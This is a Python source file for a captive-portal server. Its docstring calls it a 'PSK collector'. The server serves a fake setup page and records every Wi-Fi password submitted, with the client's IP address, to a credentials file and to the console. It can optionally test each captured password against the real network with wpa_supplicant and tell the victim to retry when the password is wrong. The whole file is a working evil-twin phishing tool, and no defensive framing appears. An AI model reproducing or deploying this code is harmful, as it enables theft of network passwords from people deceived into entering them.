#!/usr/bin/env python3
"""Captive-portal PSK collector with optional offline validation.

Usage: sudo python3 server.py --port 8080 [--ssid SSID --check-iface wlan2]
POST /submit stores {ts, psk, ip}; if --check-iface is given, the PSK is tested
against the real BSSID/SSID with wpa_supplicant and the result is returned.
"""
import argparse, json, os, subprocess, tempfile, threading, time
from http.server import BaseHTTPRequestHandler, ThreadingHTTPServer
from pathlib import Path
from urllib.parse import parse_qs

HERE = Path(__file__).resolve().parent
CREDS = Path("out/portal-creds.jsonl")
CREDS.parent.mkdir(parents=True, exist_ok=True)
ARGS = argparse.Namespace()
STATE = {"busy": False, "psid": ""}


def validate(psk: str) -> bool:
    """Try to join the real network for <=18 s; serialized."""
    for _ in range(40):
        if not STATE["busy"]:
            break
        time.sleep(0.5)
    STATE["busy"] = True
    psid = STATE["psid"]
    os.makedirs(psid, exist_ok=True)
    pidfile = os.path.join(psid, "wpa.pid")
    conf = tempfile.NamedTemporaryFile("w", suffix=".conf", delete=False)
    # ctrl_interface must be set to psid or wpa_cli never reaches the daemon; -B
    # below keeps wpa_supplicant alive while the status is polled.
    conf.write(f'ctrl_interface={psid}\nupdate_config=0\n'
               f'network={{\n  ssid="{ARGS.ssid}"\n  psk="{psk}"\n}}\n')
    conf.close()
    ok = False
    try:
        subprocess.run(["wpa_supplicant", "-B", "-i", ARGS.check_iface, "-c", conf.name,
                        "-D", "nl80211", "-P", pidfile], timeout=10, capture_output=True)
        deadline = time.monotonic() + 12
        while time.monotonic() < deadline:
            status = subprocess.run(["wpa_cli", "-i", ARGS.check_iface, "-p", psid, "status"],
                                    timeout=5, capture_output=True, text=True).stdout
            if "wpa_state=COMPLETED" in status:
                ok = True
                break
            time.sleep(1)
    except Exception:
        ok = False
    finally:
        subprocess.run(["wpa_cli", "-i", ARGS.check_iface, "-p", psid, "terminate"],
                       capture_output=True)
        try:
            with open(pidfile) as fh:
                os.kill(int(fh.read().strip()), 15)
        except (OSError, ValueError):
            pass
        os.unlink(conf.name)
        STATE["busy"] = False
    return ok


class Handler(BaseHTTPRequestHandler):
    def _send(self, code: int, body: bytes, ctype="text/html; charset=utf-8", extra=None):
        self.send_response(code)
        self.send_header("Content-Type", ctype)
        self.send_header("Content-Length", str(len(body)))
        self.send_header("Cache-Control", "no-store")
        for k, v in (extra or {}).items():
            self.send_header(k, v)
        self.end_headers()
        self.wfile.write(body)

    def do_GET(self):
        if self.path in ("/", "/index.html"):
            self._send(200, (HERE / "index.html").read_bytes())
        elif self.path in ("/favicon.ico",):
            self._send(204, b"")
        else:
            self._send(200, (HERE / "index.html").read_bytes())

    def do_POST(self):
        if self.path != "/submit":
            self._send(404, b'{"ok":false}', "application/json")
            return
        n = int(self.headers.get("Content-Length", "0"))
        data = parse_qs(self.rfile.read(n).decode("utf-8", "replace"))
        psk = (data.get("psk") or [""])[0]
        rec = {"ts": time.strftime("%Y-%m-%dT%H:%M:%S"), "psk": psk,
               "ip": self.client_address[0]}
        with CREDS.open("a") as f:
            f.write(json.dumps(rec) + "\n")
        print(f"[portal] {rec['ip']} -> {psk!r}", flush=True)
        if ARGS.check_iface and ARGS.ssid:
            ok = validate(psk)
            body = json.dumps({"ok": ok, "message": "" if ok else "Incorrect password, try again."}).encode()
            self._send(200, body, "application/json")
        else:
            self._send(200, b'{"ok":false,"message":"Saved. Finish setup in the app."}', "application/json")

    def log_message(self, fmt, *a):
        return


def main():
    p = argparse.ArgumentParser()
    p.add_argument("--port", type=int, default=8080)
    p.add_argument("--bind", default="10.13.37.1")
    p.add_argument("--ssid", default="")
    p.add_argument("--check-iface", default="")
    p.add_argument("--psid", default="/tmp/portal-wpa")
    global ARGS
    ARGS = p.parse_args()
    STATE["psid"] = ARGS.psid
    srv = ThreadingHTTPServer((ARGS.bind, ARGS.port), Handler)
    print(f"[portal] listening on http://{ARGS.bind}:{ARGS.port} ssid={ARGS.ssid!r} check={ARGS.check_iface or 'off'}")
    srv.serve_forever()


if __name__ == "__main__":
    main()
